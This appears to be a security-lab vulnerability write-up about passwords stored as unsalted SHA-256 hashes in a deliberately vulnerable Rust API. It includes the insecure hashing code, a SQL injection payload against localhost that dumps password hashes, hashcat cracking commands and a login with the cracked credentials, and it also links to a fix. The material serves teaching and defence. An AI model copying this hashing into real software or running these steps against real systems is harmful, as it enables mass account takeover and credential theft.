# V12 — Weak Password Storage

| Field              | Value                                                |
|--------------------|------------------------------------------------------|
| **ID**             | V12                                                  |
| **Title**          | Passwords Stored as Unsalted SHA-256 Hashes          |
| **OWASP Mapping**  | Classic Cryptographic Failure (beyond OWASP API Top 10) |
| **Affected Endpoint(s)** | `POST /register`, `POST /login` (storage & verification) |
| **Severity**       | High (CVSS 7.5)                                      |

---

## Description

User passwords are hashed using a **single round of SHA-256 with no salt**.
The resulting hash is stored in the `password_hash` column as
`sha256$<hex-digest>`.

SHA-256 is a fast cryptographic hash — **not** a password hashing function. A
modern GPU can compute billions of SHA-256 hashes per second. Without a per-user
salt, identical passwords produce identical hashes, making the entire database
vulnerable to precomputed rainbow table attacks.

An attacker who obtains the database (via SQL injection V10, backup exposure,
or a compromised debug endpoint V08) can crack most passwords in **seconds**.

---

## Vulnerable Code Pattern

```rust
// crates/api-vulnerable/src/auth/password.rs

use sha2::{Sha256, Digest};

/// Hash a password — INSECURE: no salt, fast hash
pub fn hash_password(password: &str) -> String {
    let mut hasher = Sha256::new();
    hasher.update(password.as_bytes());
    let result = hasher.finalize();
    format!("sha256${:x}", result)  // e.g. sha256$5e884898da2804...
}

/// Verify a password against the stored hash
pub fn verify_password(password: &str, stored_hash: &str) -> bool {
    let computed = hash_password(password);
    computed == stored_hash  // ⚠️ Also not constant-time comparison
}
```

```rust
// crates/api-vulnerable/src/handlers/auth.rs

pub async fn register(
    State(pool): State<PgPool>,
    Json(req): Json<RegisterRequest>,
) -> Result<Json<UserPublic>, AppError> {
    let password_hash = hash_password(&req.password);  // ⚠️ Weak hash

    let user = sqlx::query_as!(
        User,
        r#"INSERT INTO users (email, password_hash, role)
           VALUES ($1, $2, 'user')
           RETURNING *"#,
        req.email,
        password_hash,
    )
    .fetch_one(&pool)
    .await?;

    Ok(Json(UserPublic::from(user)))
}
```

Key issues:
- **No salt** — identical passwords produce identical hashes across all users.
- **Fast hash** — SHA-256 has no work factor; billions of attempts per second
  on consumer hardware.
- **No key stretching** — no iterations, no memory-hard function.
- **Non-constant-time comparison** — `==` is susceptible to timing attacks
  (minor issue compared to the hash weakness).

---

## Exploitation Steps

1. **Obtain password hashes** via SQL injection (V10):
   ```bash
   curl -s -G http://localhost:8080/notes/search \
     --data-urlencode "q=' UNION SELECT id, email, password_hash, role, created_at, updated_at FROM users --" \
     -H "Authorization: Bearer $TOKEN" | jq .
   ```

2. **Identify the hash format** — all hashes start with `sha256$`:
   ```
   sha256$5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8
   ```

3. **Look up in a rainbow table** (the sha256 of `password123`):
   ```bash
   echo -n "password123" | sha256sum
   # 5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8
   ```

4. **Crack with hashcat** (mode 1400 = raw SHA-256):
   ```bash
   # Strip the "sha256$" prefix first
   cat hashes.txt | sed 's/^sha256\$//' > raw_hashes.txt
   hashcat -m 1400 raw_hashes.txt /usr/share/wordlists/rockyou.txt
   ```

5. **Log in as any cracked user**:
   ```bash
   curl -s http://localhost:8080/login \
     -H "Content-Type: application/json" \
     -d '{"email": "alice@lab.local", "password": "password123"}'
   ```

---

## Expected PoC Output

```
$ echo -n "password123" | sha256sum
5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8

$ # Compare with extracted hash from DB:
$ # sha256$5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8
$ # ✓ Match — password is "password123"

$ # All 3 seed users (alice, bob, eve) share the same hash
$ # because they all use "password123" and there is no salt.
```

---

## Root Cause Analysis

1. **Wrong algorithm category** — SHA-256 is a message digest, not a password
   hashing function. Password hashing requires: a per-hash random salt,
   deliberate slowness (iterations/memory cost), and resistance to GPU
   acceleration.
2. **No salt** — without a unique random salt per user, identical passwords
   produce identical hashes, enabling rainbow table attacks and revealing which
   users share passwords.
3. **No security review** — a simple code review or dependency audit would have
   flagged the absence of `argon2`, `bcrypt`, or `scrypt`.

---

## Impact

| Impact Area                | Detail                                            |
|----------------------------|---------------------------------------------------|
| **Mass Account Takeover**  | All passwords crackable in seconds with rainbow tables |
| **Credential Stuffing**    | Cracked passwords reused on other services         |
| **Chained with V10**       | SQLi → hash dump → instant crack → full access     |
| **Identical Hash Leakage** | Reveals which users share the same password        |
| **Compliance Violation**   | NIST SP 800-63B requires memory-hard password hashing |

---

## Fix Reference

→ [F12 — Strong Password Hashing Fix](../06-fixes/F12-strong-hash-fix.md)

---

## Exploit Script Reference

→ `scripts/exploits/e12_weak_hash.py`
